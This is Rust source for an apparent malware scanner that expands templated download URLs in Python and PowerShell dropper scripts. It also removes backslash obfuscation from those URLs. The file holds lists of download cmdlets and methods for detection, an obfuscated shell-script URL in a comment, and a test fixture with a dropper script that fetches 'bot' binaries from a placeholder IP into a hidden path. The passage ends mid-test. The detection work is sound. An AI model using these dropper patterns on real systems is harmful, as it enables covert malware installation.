//! Bounded variable-URL expansion for Python and PowerShell droppers.
//!
//! Mirroring [`super::shell_vars`], this module tracks bounded literal and
//! collection bindings (`host = "198.51.100.10"`, `for a in ["x86_64", "arm"]:`,
//! `$h = "198.51.100.10"; foreach ($a in @("x64","arm64"))`) and expands
//! templated download URLs passed to HTTP client calls (`urllib.request.urlretrieve`,
//! `requests.get`, `iwr`, `irm`, `WebClient.DownloadFile`, etc.) into concrete
//! `RefKind::UrlFetch` references tagged [`super::tag::AST_FETCH_CALL`].

use std::collections::HashMap;

use filefacts::tree_sitter::Node;
use filefacts::{ParsedFile, RefKind, Reference};

use crate::fetch::is_http_url;

use super::found::{self, Found};
use super::urls;

const MAX_NODES: usize = 20_000;
const MAX_VARS: usize = 64;
const MAX_VALUES_PER_VAR: usize = 16;
const MAX_VALUE_LEN: usize = 256;
const MAX_EXPANSIONS_PER_EXPR: usize = 16;
const MAX_TOTAL_EXPANDED_URLS: usize = 64;
const MAX_EXPR_DEPTH: usize = 8;
/// The most pieces or arguments one template is built from. Each holds up to
/// [`MAX_VALUES_PER_VAR`] values, copied for every mention of a variable.
const MAX_PARTS_PER_EXPR: usize = 64;

/// Add `part` to `parts`, or `None` when the expression already has
/// [`MAX_PARTS_PER_EXPR`].
fn add_part(parts: &mut Vec<Vec<String>>, part: Vec<String>) -> Option<()> {
    (parts.len() < MAX_PARTS_PER_EXPR).then(|| parts.push(part))
}

/// Expand bounded Python variable and loop bindings in HTTP fetch calls.
pub(super) fn scan_python(parsed: &ParsedFile<'_>, out: &mut Found<'_>) {
    scan_python_impl(parsed, None, false, out);
}

/// Scan an inline `python -c` snippet (from a shell or crontab command) for
/// HTTP fetch calls — including plain literals, variable-expanded URLs, and
/// backslash-obfuscated URLs — citing the enclosing command's offset.
pub(super) fn scan_python_snippet(
    code: &str,
    offset_override: Option<u64>,
    out: &mut Found<'_>,
) -> usize {
    const MAX_SNIPPET_BYTES: usize = 32 * 1024;
    if out.is_full() || code.is_empty() || code.len() > MAX_SNIPPET_BYTES {
        return 0;
    }
    let parsed = filefacts::OpenOptions::new()
        .file_type(filefacts::FileType::Python)
        .open(code.as_bytes());
    scan_python_impl(&parsed, offset_override, true, out)
}

fn scan_python_impl(
    parsed: &ParsedFile<'_>,
    offset_override: Option<u64>,
    emit_plain_literals: bool,
    out: &mut Found<'_>,
) -> usize {
    if out.is_full() {
        return 0;
    }
    let Some(ast) = parsed.source_ast() else {
        return 0;
    };
    let bytes = parsed.bytes();
    let mut vars: HashMap<String, Vec<String>> = HashMap::new();
    let mut visited = 0usize;
    let mut emitted = 0usize;

    let mut stack = vec![ast.tree.root_node()];
    while let Some(node) = stack.pop() {
        if visited >= MAX_NODES || emitted >= MAX_TOTAL_EXPANDED_URLS || out.is_full() {
            break;
        }
        visited += 1;

        match node.kind() {
            "assignment" => {
                if let (Some(left), Some(right)) = (
                    node.child_by_field_name("left"),
                    node.child_by_field_name("right"),
                ) && left.kind() == "identifier"
                    && let Some(name) = node_text(left, bytes)
                    && let Some(values) = eval_py_expr(right, bytes, &vars, 0)
                {
                    for val in values {
                        insert_var(&mut vars, name.to_owned(), val);
                    }
                }
                continue;
            }
            "for_statement" => {
                if let (Some(left), Some(right)) = (
                    node.child_by_field_name("left"),
                    node.child_by_field_name("right"),
                ) && left.kind() == "identifier"
                    && let Some(name) = node_text(left, bytes)
                    && let Some(values) = eval_py_iterable(right, bytes, &vars)
                {
                    for val in values {
                        insert_var(&mut vars, name.to_owned(), val);
                    }
                }
                if let Some(body) = node.child_by_field_name("body") {
                    stack.push(body);
                }
                continue;
            }
            "call" => {
                emitted += collect_py_fetch_call(
                    node,
                    bytes,
                    &vars,
                    offset_override,
                    emit_plain_literals,
                    MAX_TOTAL_EXPANDED_URLS.saturating_sub(emitted),
                    out,
                );
            }
            _ => {}
        }

        let count = node.child_count();
        for idx in (0..count).rev() {
            if let Some(child) = node.child(idx) {
                stack.push(child);
            }
        }
    }
    emitted
}

fn collect_py_fetch_call(
    call: Node<'_>,
    bytes: &[u8],
    vars: &HashMap<String, Vec<String>>,
    offset_override: Option<u64>,
    emit_plain_literals: bool,
    budget: usize,
    out: &mut Found<'_>,
) -> usize {
    if budget == 0 {
        return 0;
    }
    let Some(func) = call.child_by_field_name("function") else {
        return 0;
    };
    let Some(callee) = node_text(func, bytes) else {
        return 0;
    };
    let method = callee.rsplit('.').next().unwrap_or(callee);
    if !matches!(
        method,
        "urlretrieve" | "urlopen" | "Request" | "get" | "post" | "head" | "request" | "download"
    ) {
        return 0;
    }
    let Some(args) = call.child_by_field_name("arguments") else {
        return 0;
    };

    let offset = Some(offset_override.unwrap_or(call.start_byte() as u64));
    let mut emitted = 0usize;
    let mut cursor = args.walk();
    for arg in args.named_children(&mut cursor) {
        if emitted >= budget || out.is_full() {
            break;
        }
        let expr = if arg.kind() == "keyword_argument" {
            let Some(k) = arg
                .child_by_field_name("name")
                .and_then(|n| node_text(n, bytes))
            else {
                continue;
            };
            if !matches!(k, "url" | "uri") {
                continue;
            }
            let Some(v) = arg.child_by_field_name("value") else {
                continue;
            };
            v
        } else {
            arg
        };
        // Plain literal URLs without variables or backslash obfuscation are
        // already covered by `urls::urls` in standalone Python files; inline
        // `-c` snippets emit them here so they carry `ast-fetch-call`.
        if !emit_plain_literals && is_plain_py_literal(expr, bytes) {
            continue;
        }
        let Some(candidates) = eval_py_expr(expr, bytes, vars, 0) else {
            continue;
        };
        let raw = node_text(expr, bytes).unwrap_or("");
        emitted += emit_valid_http_urls(candidates, raw, offset, budget - emitted, out);
    }
    emitted
}

fn is_plain_py_literal(node: Node<'_>, bytes: &[u8]) -> bool {
    if node.kind() != "string" {
        return false;
    }
    if node_text(node, bytes).is_some_and(|text| text.contains('\\')) {
        return false;
    }
    let mut cursor = node.walk();
    !node
        .named_children(&mut cursor)
        .any(|c| c.kind() == "interpolation")
}

fn eval_py_iterable(
    node: Node<'_>,
    bytes: &[u8],
    vars: &HashMap<String, Vec<String>>,
) -> Option<Vec<String>> {
    match node.kind() {
        "list" | "tuple" | "set" => eval_py_collection(node, bytes, vars, 0),
        "identifier" => {
            let name = node_text(node, bytes)?;
            vars.get(name).cloned()
        }
        "call" => {
            // `"x86_64 arm64".split()` or `archs.split()`
            let func = node.child_by_field_name("function")?;
            if func.kind() != "attribute" {
                return None;
            }
            let attr = func.child_by_field_name("attribute")?;
            if node_text(attr, bytes) != Some("split") {
                return None;
            }
            let obj = func.child_by_field_name("object")?;
            let values = eval_py_expr(obj, bytes, vars, 0)?;
            let mut out = Vec::new();
            for s in values {
                for word in s.split_whitespace() {
                    if out.len() >= MAX_VALUES_PER_VAR {
                        break;
                    }
                    if word.len() <= MAX_VALUE_LEN {
                        out.push(word.to_owned());
                    }
                }
            }
            (!out.is_empty()).then_some(out)
        }
        _ => None,
    }
}

fn eval_py_collection(
    node: Node<'_>,
    bytes: &[u8],
    vars: &HashMap<String, Vec<String>>,
    depth: usize,
) -> Option<Vec<String>> {
    if depth > MAX_EXPR_DEPTH {
        return None;
    }
    let mut out = Vec::new();
    let mut cursor = node.walk();
    for item in node.named_children(&mut cursor) {
        if out.len() >= MAX_VALUES_PER_VAR {
            break;
        }
        if let Some(vals) = eval_py_expr(item, bytes, vars, depth + 1) {
            for v in vals {
                if out.len() >= MAX_VALUES_PER_VAR {
                    break;
                }
                if !out.contains(&v) {
                    out.push(v);
                }
            }
        }
    }
    (!out.is_empty()).then_some(out)
}

fn eval_py_expr(
    node: Node<'_>,
    bytes: &[u8],
    vars: &HashMap<String, Vec<String>>,
    depth: usize,
) -> Option<Vec<String>> {
    if depth > MAX_EXPR_DEPTH {
        return None;
    }
    match node.kind() {
        "identifier" => {
            let name = node_text(node, bytes)?;
            let vals = vars.get(name)?;
            (!vals.is_empty()).then(|| vals.clone())
        }
        "integer" => {
            let text = node_text(node, bytes)?;
            (text.len() <= 16).then(|| vec![text.to_owned()])
        }
        "list" | "tuple" | "set" => eval_py_collection(node, bytes, vars, depth + 1),
        "parenthesized_expression" => {
            let inner = node.named_child(0)?;
            eval_py_expr(inner, bytes, vars, depth + 1)
        }
        "string" => eval_py_string(node, bytes, vars, depth + 1),
        "concatenated_string" => {
            let mut parts = Vec::new();
            let mut cursor = node.walk();
            for child in node.named_children(&mut cursor) {
                add_part(&mut parts, eval_py_expr(child, bytes, vars, depth + 1)?)?;
            }
            combine_parts(parts)
        }
        "binary_operator" => {
            let left = node.child_by_field_name("left")?;
            let op = node.child_by_field_name("operator")?;
            let right = node.child_by_field_name("right")?;
            match node_text(op, bytes)? {
                "+" => {
                    let l = eval_py_expr(left, bytes, vars, depth + 1)?;
                    let r = eval_py_expr(right, bytes, vars, depth + 1)?;
                    combine_parts(vec![l, r])
                }
                "%" => eval_py_percent_format(left, right, bytes, vars, depth + 1),
                _ => None,
            }
        }
        "call" => eval_py_str_format(node, bytes, vars, depth + 1),
        _ => None,
    }
}

fn eval_py_string(
    node: Node<'_>,
    bytes: &[u8],
    vars: &HashMap<String, Vec<String>>,
    depth: usize,
) -> Option<Vec<String>> {
    let mut parts: Vec<Vec<String>> = Vec::new();
    let mut cursor = node.walk();
    for child in node.named_children(&mut cursor) {
        match child.kind() {
            "string_start" | "string_end" => {}
            "string_content" => {
                let text = node_text(child, bytes)?;
                if text.len() > MAX_VALUE_LEN {
                    return None;
                }
                add_part(&mut parts, vec![text.to_owned()])?;
            }
            "interpolation" => {
                let expr = child.child_by_field_name("expression")?;
                add_part(&mut parts, eval_py_expr(expr, bytes, vars, depth + 1)?)?;
            }
            _ => return None,
        }
    }
    if parts.is_empty() {
        return Some(vec![String::new()]);
    }
    combine_parts(parts)
}

fn eval_py_percent_format(
    left: Node<'_>,
    right: Node<'_>,
    bytes: &[u8],
    vars: &HashMap<String, Vec<String>>,
    depth: usize,
) -> Option<Vec<String>> {
    let templates = eval_py_expr(left, bytes, vars, depth + 1)?;
    if templates.len() != 1 {
        return None;
    }
    let tmpl = &templates[0];
    let arg_lists: Vec<Vec<String>> = if right.kind() == "tuple" {
        let mut out = Vec::new();
        let mut cursor = right.walk();
        for elem in right.named_children(&mut cursor) {
            add_part(&mut out, eval_py_expr(elem, bytes, vars, depth + 1)?)?;
        }
        out
    } else {
        vec![eval_py_expr(right, bytes, vars, depth + 1)?]
    };

    let mut parts: Vec<Vec<String>> = Vec::new();
    let mut arg_idx = 0usize;
    let mut rest = tmpl.as_str();
    while let Some(pos) = rest.find('%') {
        if pos > 0 {
            add_part(&mut parts, vec![rest[..pos].to_owned()])?;
        }
        let after = rest.get(pos + 1..)?;
        if let Some(tail) = after.strip_prefix('%') {
            add_part(&mut parts, vec!["%".to_owned()])?;
            rest = tail;
            continue;
        }
        if let Some(tail) = after.strip_prefix('s').or_else(|| after.strip_prefix('d')) {
            add_part(&mut parts, arg_lists.get(arg_idx)?.clone())?;
            arg_idx += 1;
            rest = tail;
            continue;
        }
        return None;
    }
    if !rest.is_empty() {
        add_part(&mut parts, vec![rest.to_owned()])?;
    }
    (arg_idx == arg_lists.len()).then(|| combine_parts(parts))?
}

fn eval_py_str_format(
    call: Node<'_>,
    bytes: &[u8],
    vars: &HashMap<String, Vec<String>>,
    depth: usize,
) -> Option<Vec<String>> {
    let func = call.child_by_field_name("function")?;
    if func.kind() != "attribute" {
        return None;
    }
    let attr = func.child_by_field_name("attribute")?;
    if node_text(attr, bytes) != Some("format") {
        return None;
    }
    let obj = func.child_by_field_name("object")?;
    let templates = eval_py_expr(obj, bytes, vars, depth + 1)?;
    if templates.len() != 1 {
        return None;
    }
    let tmpl = &templates[0];
    let args = call.child_by_field_name("arguments")?;

    let mut positional: Vec<Vec<String>> = Vec::new();
    let mut named: HashMap<&str, Vec<String>> = HashMap::new();
    let mut cursor = args.walk();
    for arg in args.named_children(&mut cursor) {
        if arg.kind() == "keyword_argument" {
            let k = arg
                .child_by_field_name("name")
                .and_then(|n| node_text(n, bytes))?;
            let v = arg.child_by_field_name("value")?;
            if named.len() >= MAX_PARTS_PER_EXPR {
                return None;
            }
            named.insert(k, eval_py_expr(v, bytes, vars, depth + 1)?);
        } else {
            add_part(&mut positional, eval_py_expr(arg, bytes, vars, depth + 1)?)?;
        }
    }

    let mut parts: Vec<Vec<String>> = Vec::new();
    let mut auto_idx = 0usize;
    let mut rest = tmpl.as_str();
    while let Some(open) = rest.find('{') {
        if open > 0 {
            add_part(&mut parts, vec![rest[..open].to_owned()])?;
        }
        let after = rest.get(open + 1..)?;
        let close = after.find('}')?;
        let key = &after[..close];
        let values = if key.is_empty() {
            let v = positional.get(auto_idx)?.clone();
            auto_idx += 1;
            v
        } else if let Ok(idx) = key.parse::<usize>() {
            positional.get(idx)?.clone()
        } else {
            named.get(key)?.clone()
        };
        add_part(&mut parts, values)?;
        rest = &after[close + 1..];
    }
    if !rest.is_empty() {
        add_part(&mut parts, vec![rest.to_owned()])?;
    }
    combine_parts(parts)
}

/// Expand bounded PowerShell variable and `foreach` bindings in HTTP fetch
/// cmdlets (`iwr`, `irm`, `Invoke-WebRequest`, `Invoke-RestMethod`, `curl`,
/// `wget`, `Start-BitsTransfer`) and `.NET` `WebClient`/`HttpClient` calls.
pub(super) fn scan_powershell(parsed: &ParsedFile<'_>, out: &mut Found<'_>) {
    if out.is_full() {
        return;
    }
    let Some(ast) = parsed.source_ast() else {
        return;
    };
    let bytes = parsed.bytes();
    let mut vars: HashMap<String, Vec<String>> = HashMap::new();
    let mut visited = 0usize;
    let mut emitted = 0usize;

    let mut stack = vec![ast.tree.root_node()];
    while let Some(node) = stack.pop() {
        if visited >= MAX_NODES || emitted >= MAX_TOTAL_EXPANDED_URLS || out.is_full() {
            break;
        }
        visited += 1;

        match node.kind() {
            "assignment_expression" => {
                collect_ps_assignment(node, bytes, &mut vars);
                continue;
            }
            "foreach_statement" => {
                collect_ps_foreach(node, bytes, &mut vars);
                if let Some(body) = find_child_kind(node, "statement_block") {
                    stack.push(body);
                }
                continue;
            }
            "command" => {
                emitted += collect_ps_command(
                    node,
                    bytes,
                    &vars,
                    MAX_TOTAL_EXPANDED_URLS.saturating_sub(emitted),
                    out,
                );
                continue;
            }
            "invokation_expression" | "invocation_expression" => {
                emitted += collect_ps_method_call(
                    node,
                    bytes,
                    &vars,
                    MAX_TOTAL_EXPANDED_URLS.saturating_sub(emitted),
                    out,
                );
            }
            _ => {}
        }

        let count = node.child_count();
        for idx in (0..count).rev() {
            if let Some(child) = node.child(idx) {
                stack.push(child);
            }
        }
    }
}

fn collect_ps_assignment(node: Node<'_>, bytes: &[u8], vars: &mut HashMap<String, Vec<String>>) {
    let mut cursor = node.walk();
    let mut named = node.named_children(&mut cursor);
    let Some(lhs) = named.next() else {
        return;
    };
    let Some(var_name) = extract_ps_var_name(lhs, bytes) else {
        return;
    };
    // Skip operator node if named; take the last named child as the RHS.
    let Some(rhs) = named.last() else {
        return;
    };
    if let Some(values) = eval_ps_expr(rhs, bytes, vars, 0) {
        for val in values {
            insert_var(vars, var_name.clone(), val);
        }
    }
}

fn collect_ps_foreach(node: Node<'_>, bytes: &[u8], vars: &mut HashMap<String, Vec<String>>) {
    let mut cursor = node.walk();
    let mut var_name: Option<String> = None;
    let mut iter_node: Option<Node<'_>> = None;
    for child in node.named_children(&mut cursor) {
        if child.kind() == "statement_block" {
            break;
        }
        if var_name.is_none() {
            if let Some(name) = extract_ps_var_name(child, bytes) {
                var_name = Some(name);
            }
        } else if iter_node.is_none() {
            iter_node = Some(child);
        }
    }
    let (Some(name), Some(iter)) = (var_name, iter_node) else {
        return;
    };
    if let Some(values) = eval_ps_expr(iter, bytes, vars, 0) {
        for val in values {
            insert_var(vars, name.clone(), val);
        }
    }
}

fn collect_ps_command(
    cmd: Node<'_>,
    bytes: &[u8],
    vars: &HashMap<String, Vec<String>>,
    budget: usize,
    out: &mut Found<'_>,
) -> usize {
    if budget == 0 {
        return 0;
    }
    let Some(name_node) = cmd.child_by_field_name("command_name") else {
        return 0;
    };
    let Some(cmd_name) = node_text(name_node, bytes) else {
        return 0;
    };
    let lower = cmd_name.to_ascii_lowercase();
    if !matches!(
        lower.as_str(),
        "iwr"
            | "irm"
            | "invoke-webrequest"
            | "invoke-restmethod"
            | "curl"
            | "wget"
            | "start-bitstransfer"
    ) {
        return 0;
    }
    let Some(elems) = cmd.child_by_field_name("command_elements") else {
        return 0;
    };
    let offset = Some(cmd.start_byte() as u64);
    let mut emitted = 0usize;
    let mut cursor = elems.walk();
    for elem in elems.named_children(&mut cursor) {
        if emitted >= budget || out.is_full() {
            break;
        }
        let Some(raw) = node_text(elem, bytes) else {
            continue;
        };
        if !raw.contains('$') {
            continue;
        }
        let Some(candidates) = eval_ps_expr(elem, bytes, vars, 0) else {
            continue;
        };
        emitted += emit_valid_http_urls(candidates, raw, offset, budget - emitted, out);
    }
    emitted
}

fn collect_ps_method_call(
    node: Node<'_>,
    bytes: &[u8],
    vars: &HashMap<String, Vec<String>>,
    budget: usize,
    out: &mut Found<'_>,
) -> usize {
    if budget == 0 {
        return 0;
    }
    // Read near the argument list, where the method is named, not whole: the
    // receiver and arguments can hold a chain of calls, each its own node here.
    const CALLEE_WINDOW: usize = 1024;
    let mut cursor = node.walk();
    let arguments = node
        .named_children(&mut cursor)
        .filter(|child| child.kind() == "argument_list")
        .last()
        .map_or(node.end_byte(), |arguments| arguments.start_byte());
    let start = node
        .start_byte()
        .max(arguments.saturating_sub(CALLEE_WINDOW));
    let end = node.end_byte().min(arguments.saturating_add(CALLEE_WINDOW));
    let Some(callee) = bytes.get(start..end) else {
        return 0;
    };
    let lower = String::from_utf8_lossy(callee).to_ascii_lowercase();
    if ![
        "downloadfile",
        "downloadstring",
        "downloaddata",
        "openread",
        "getstringasync",
        "getbytearrayasync",
    ]
    .iter()
    .any(|m| lower.contains(m))
    {
        return 0;
    }
    let Some(arg_list) = find_descendant_kind(node, "argument_expression_list", 4)
        .or_else(|| find_descendant_kind(node, "argument_list", 4))
    else {
        return 0;
    };
    let offset = Some(node.start_byte() as u64);
    let mut emitted = 0usize;
    let mut cursor = arg_list.walk();
    for arg in arg_list.named_children(&mut cursor) {
        if emitted >= budget || out.is_full() {
            break;
        }
        let Some(raw) = node_text(arg, bytes) else {
            continue;
        };
        if !raw.contains('$') {
            continue;
        }
        let Some(candidates) = eval_ps_expr(arg, bytes, vars, 0) else {
            continue;
        };
        emitted += emit_valid_http_urls(candidates, raw, offset, budget - emitted, out);
    }
    emitted
}

/// Peel `tree-sitter-powershell`'s deep single-child precedence wrapper chain
/// (`pipeline` -> `logical_expression` -> ... -> `unary_expression`) in a flat
/// loop without consuming recursion depth.
fn unwrap_ps_chain(mut node: Node<'_>) -> Node<'_> {
    for _ in 0..32 {
        let is_wrapper = matches!(
            node.kind(),
            "pipeline"
                | "pipeline_chain"
                | "left_assignment_expression"
                | "logical_expression"
                | "bitwise_expression"
                | "comparison_expression"
                | "additive_expression"
                | "multiplicative_expression"
                | "format_expression"
                | "range_expression"
                | "array_literal_expression"
                | "unary_expression"
                | "expression_with_unary_operator"
                | "string_literal"
                | "parenthesized_expression"
                | "sub_expression"
                | "argument_expression"
                | "logical_argument_expression"
                | "bitwise_argument_expression"
                | "comparison_argument_expression"
                | "additive_argument_expression"
                | "multiplicative_argument_expression"
                | "format_argument_expression"
                | "range_argument_expression"
                | "command_element"
                | "statement"
                | "statement_list"
                | "statements"
        );
        if is_wrapper
            && node.named_child_count() == 1
            && let Some(only) = node.named_child(0)
        {
            node = only;
            continue;
        }
        break;
    }
    node
}

fn eval_ps_expr(
    node: Node<'_>,
    bytes: &[u8],
    vars: &HashMap<String, Vec<String>>,
    depth: usize,
) -> Option<Vec<String>> {
    if depth > MAX_EXPR_DEPTH {
        return None;
    }
    let node = unwrap_ps_chain(node);
    match node.kind() {
        "variable" => {
            let name = extract_ps_var_name(node, bytes)?;
            let vals = vars.get(&name)?;
            (!vals.is_empty()).then(|| vals.clone())
        }
        "integer_literal" | "decimal_integer_literal" => {
            let text = node_text(node, bytes)?;
            (text.len() <= 16).then(|| vec![text.to_owned()])
        }
        "verbatim_string_characters" => {
            let text = node_text(node, bytes)?;
            let inner = text.strip_prefix('\'')?.strip_suffix('\'')?;
            (inner.len() <= MAX_VALUE_LEN).then(|| vec![inner.to_owned()])
        }
        "expandable_string_literal" => {
            let text = node_text(node, bytes)?;
            let inner = text.strip_prefix('"')?.strip_suffix('"')?;
            expand_ps_template(inner, vars)
        }
        "array_expression" | "array_literal_expression" | "statement_list" | "statements" => {
            let mut out = Vec::new();
            let mut cursor = node.walk();
            for child in node.named_children(&mut cursor) {
                if out.len() >= MAX_VALUES_PER_VAR {
                    break;
                }
                if let Some(vals) = eval_ps_expr(child, bytes, vars, depth + 1) {
                    for v in vals {
                        if out.len() >= MAX_VALUES_PER_VAR {
                            break;
                        }
                        if !out.contains(&v) {
                            out.push(v);
                        }
                    }
                }
            }
            (!out.is_empty()).then_some(out)
        }
        "additive_expression" | "additive_argument_expression" => {
            let mut cursor = node.walk();
            let children: Vec<Node<'_>> = node.named_children(&mut cursor).collect();
            if children.len() == 2 {
                let l = eval_ps_expr(children[0], bytes, vars, depth + 1)?;
                let r = eval_ps_expr(children[1], bytes, vars, depth + 1)?;
                return combine_parts(vec![l, r]);
            }
            None
        }
        "format_expression" | "format_argument_expression" => {
            let mut cursor = node.walk();
            let children: Vec<Node<'_>> = node
                .named_children(&mut cursor)
                .filter(|c| c.kind() != "format_operator")
                .collect();
            if children.len() == 2 {
                return eval_ps_format_op(children[0], children[1], bytes, vars, depth + 1);
            }
            None
        }
        _ => {
            // Unquoted bare argument containing `$` (e.g. `iwr http://$h/$a`).
            let raw = node_text(node, bytes)?;
            if raw.contains('$') && !raw.starts_with('\'') && !raw.contains([' ', '\t', '\n', '\r'])
            {
                return expand_ps_template(raw.trim_matches('"'), vars);
            }
            None
        }
    }
}

fn eval_ps_format_op(
    left: Node<'_>,
    right: Node<'_>,
    bytes: &[u8],
    vars: &HashMap<String, Vec<String>>,
    depth: usize,
) -> Option<Vec<String>> {
    let templates = eval_ps_expr(left, bytes, vars, depth + 1)?;
    if templates.len() != 1 {
        return None;
    }
    let tmpl = &templates[0];
    let arg_lists = collect_ps_format_args(right, bytes, vars, depth + 1)?;

    let mut parts: Vec<Vec<String>> = Vec::new();
    let mut rest = tmpl.as_str();
    while let Some(open) = rest.find('{') {
        if open > 0 {
            add_part(&mut parts, vec![rest[..open].to_owned()])?;
        }
        let after = rest.get(open + 1..)?;
        let close = after.find('}')?;
        let idx: usize = after[..close].parse().ok()?;
        add_part(&mut parts, arg_lists.get(idx)?.clone())?;
        rest = &after[close + 1..];
    }
    if !rest.is_empty() {
        add_part(&mut parts, vec![rest.to_owned()])?;
    }
    combine_parts(parts)
}

fn collect_ps_format_args(
    node: Node<'_>,
    bytes: &[u8],
    vars: &HashMap<String, Vec<String>>,
    depth: usize,
) -> Option<Vec<Vec<String>>> {
    if depth > MAX_EXPR_DEPTH {
        return None;
    }
    let node = unwrap_ps_chain(node);
    if node.kind() == "array_literal_expression" {
        let mut out = Vec::new();
        let mut cursor = node.walk();
        for child in node.named_children(&mut cursor) {
            add_part(&mut out, eval_ps_expr(child, bytes, vars, depth + 1)?)?;
        }
        return (!out.is_empty()).then_some(out);
    }
    Some(vec![eval_ps_expr(node, bytes, vars, depth + 1)?])
}

/// Expand `$var` and `${var}` placeholders inside a PowerShell double-quoted
/// or bare template string.
fn expand_ps_template(tmpl: &str, vars: &HashMap<String, Vec<String>>) -> Option<Vec<String>> {
    let mut parts: Vec<Vec<String>> = Vec::new();
    let mut literal = String::new();
    let bytes = tmpl.as_bytes();
    let mut i = 0usize;

    while i < bytes.len() {
        let b = bytes[i];
        if b == b'$' {
            if !literal.is_empty() {
                add_part(&mut parts, vec![std::mem::take(&mut literal)])?;
            }
            let (name, next_i) = if bytes.get(i + 1) == Some(&b'{') {
                let close = bytes[i + 2..].iter().position(|&c| c == b'}')?;
                let inner = &tmpl[i + 2..i + 2 + close];
                if !is_ps_ident(inner) {
                    return None;
                }
                (inner.to_ascii_lowercase(), i + 3 + close)
            } else if let Some(&first) = bytes.get(i + 1)
                && (first.is_ascii_alphabetic() || first == b'_')
            {
                let mut end = i + 2;
                while end < bytes.len()
                    && (bytes[end].is_ascii_alphanumeric() || bytes[end] == b'_')
                {
                    end += 1;
                }
                (tmpl[i + 1..end].to_ascii_lowercase(), end)
            } else {
                return None;
            };
            let values = vars.get(&name)?;
            if values.is_empty() {
                return None;
            }
            add_part(&mut parts, values.clone())?;
            i = next_i;
            continue;
        }
        let ch = tmpl[i..].chars().next()?;
        literal.push(ch);
        i += ch.len_utf8();
        if literal.len() > MAX_VALUE_LEN {
            return None;
        }
    }
    if !literal.is_empty() {
        add_part(&mut parts, vec![literal])?;
    }
    combine_parts(parts)
}

fn extract_ps_var_name(node: Node<'_>, bytes: &[u8]) -> Option<String> {
    let node = unwrap_ps_chain(node);
    if node.kind() == "variable" {
        let raw = node_text(node, bytes)?;
        let stripped = raw.strip_prefix('$')?;
        let name = stripped
            .strip_prefix('{')
            .and_then(|s| s.strip_suffix('}'))
            .unwrap_or(stripped);
        return is_ps_ident(name).then(|| name.to_ascii_lowercase());
    }
    None
}

fn is_ps_ident(s: &str) -> bool {
    let mut b = s.bytes();
    let Some(first) = b.next() else {
        return false;
    };
    (first.is_ascii_alphabetic() || first == b'_')
        && b.all(|c| c.is_ascii_alphanumeric() || c == b'_')
}

fn find_child_kind<'a>(node: Node<'a>, kind: &str) -> Option<Node<'a>> {
    let mut cursor = node.walk();
    node.named_children(&mut cursor).find(|c| c.kind() == kind)
}

fn find_descendant_kind<'a>(node: Node<'a>, kind: &str, max_depth: usize) -> Option<Node<'a>> {
    if node.kind() == kind {
        return Some(node);
    }
    if max_depth == 0 {
        return None;
    }
    let mut cursor = node.walk();
    for child in node.named_children(&mut cursor) {
        if let Some(found) = find_descendant_kind(child, kind, max_depth - 1) {
            return Some(found);
        }
    }
    None
}

/// Remove shell/script backslash obfuscation inserted into an HTTP(S) fetch URL
/// (e.g. `http://ki\s\s.a-d\og.t\o\p/t.sh` -> `http://kiss.a-dog.top/t.sh`).
/// Only invoked on arguments already positioned inside an explicit HTTP fetch
/// call, never on regexes or arbitrary text.
pub(super) fn deobfuscate_backslash_url(raw: &str) -> String {
    if !raw.contains('\\') || !is_http_url(raw) {
        return raw.to_owned();
    }
    let mut out = String::with_capacity(raw.len());
    let mut chars = raw.chars().peekable();
    while let Some(ch) = chars.next() {
        if ch == '\\' {
            // Skip one or more consecutive backslashes before a normal URL char.
            let mut rest = chars.clone();
            while rest.peek() == Some(&'\\') {
                rest.next();
            }
            if rest.peek().is_some_and(|c| {
                c.is_ascii_alphanumeric()
                    || matches!(
                        c,
                        '.' | '-' | '_' | '/' | ':' | '?' | '&' | '=' | '%' | '~' | '+' | '@'
                    )
            }) {
                while chars.peek() == Some(&'\\') {
                    chars.next();
                }
                continue;
            }
        }
        out.push(ch);
    }
    out
}

fn emit_valid_http_urls(
    candidates: Vec<String>,
    raw: &str,
    offset: Option<u64>,
    budget: usize,
    out: &mut Found<'_>,
) -> usize {
    let mut locators = Vec::new();
    for candidate in candidates {
        if locators.len() >= budget {
            break;
        }
        let candidate = if candidate.contains('\\') && is_http_url(&candidate) {
            deobfuscate_backslash_url(&candidate)
        } else {
            candidate
        };
        if candidate.is_empty()
            || candidate.len() > MAX_VALUE_LEN
            || !is_http_url(&candidate)
            || candidate.bytes().any(|b| {
                b.is_ascii_control()
                    || b.is_ascii_whitespace()
                    || matches!(b, b'$' | b'{' | b'}' | b'`' | b'"' | b'\'')
            })
            || urls::untemplated(&candidate) != Some(candidate.as_str())
        {
            continue;
        }
        locators.push(urls::url_locator(&candidate));
    }
    let count = locators.len();
    for locator in locators {
        let mut reference = Reference::new(
            locator,
            RefKind::UrlFetch,
            super::tag::AST_FETCH_CALL,
            found::clip(raw),
        );
        reference.offset = offset;
        out.supersede(reference, &[super::STRING_SOURCE]);
    }
    count
}

fn insert_var(vars: &mut HashMap<String, Vec<String>>, name: String, value: String) {
    if value.is_empty() || value.len() > MAX_VALUE_LEN {
        return;
    }
    if !vars.contains_key(&name) && vars.len() >= MAX_VARS {
        return;
    }
    let entry = vars.entry(name).or_default();
    if entry.len() < MAX_VALUES_PER_VAR && !entry.contains(&value) {
        entry.push(value);
    }
}

fn combine_parts(parts: Vec<Vec<String>>) -> Option<Vec<String>> {
    let mut acc = vec![String::new()];
    for choices in parts {
        if choices.is_empty() {
            return None;
        }
        let mut next = Vec::with_capacity(
            acc.len()
                .saturating_mul(choices.len())
                .min(MAX_EXPANSIONS_PER_EXPR),
        );
        for prefix in &acc {
            for suffix in &choices {
                if next.len() >= MAX_EXPANSIONS_PER_EXPR {
                    break;
                }
                if prefix.len() + suffix.len() > MAX_VALUE_LEN {
                    continue;
                }
                let mut combined = String::with_capacity(prefix.len() + suffix.len());
                combined.push_str(prefix);
                combined.push_str(suffix);
                next.push(combined);
            }
            if next.len() >= MAX_EXPANSIONS_PER_EXPR {
                break;
            }
        }
        if next.is_empty() {
            return None;
        }
        acc = next;
    }
    Some(acc)
}

fn node_text<'a>(node: Node<'a>, bytes: &'a [u8]) -> Option<&'a str> {
    std::str::from_utf8(bytes.get(node.byte_range())?).ok()
}

#[cfg(test)]
mod tests {
    use super::super::references_in_bytes;
    use super::super::tests::locators;

    #[test]
    fn python_expands_fstring_format_percent_and_concat_dropper_urls() {
        let script = br#"import urllib.request, requests
host = "198.51.100.10"
port = 8080
archs = ["x86_64", "arm64"]
for arch in archs:
    urllib.request.urlretrieve(f"http://{host}:{port}/bot.{arch}", "/dev/.sp")
url = "http://{h}/fmt.{a}".format(h=host, a="mips")
requests.get(url)
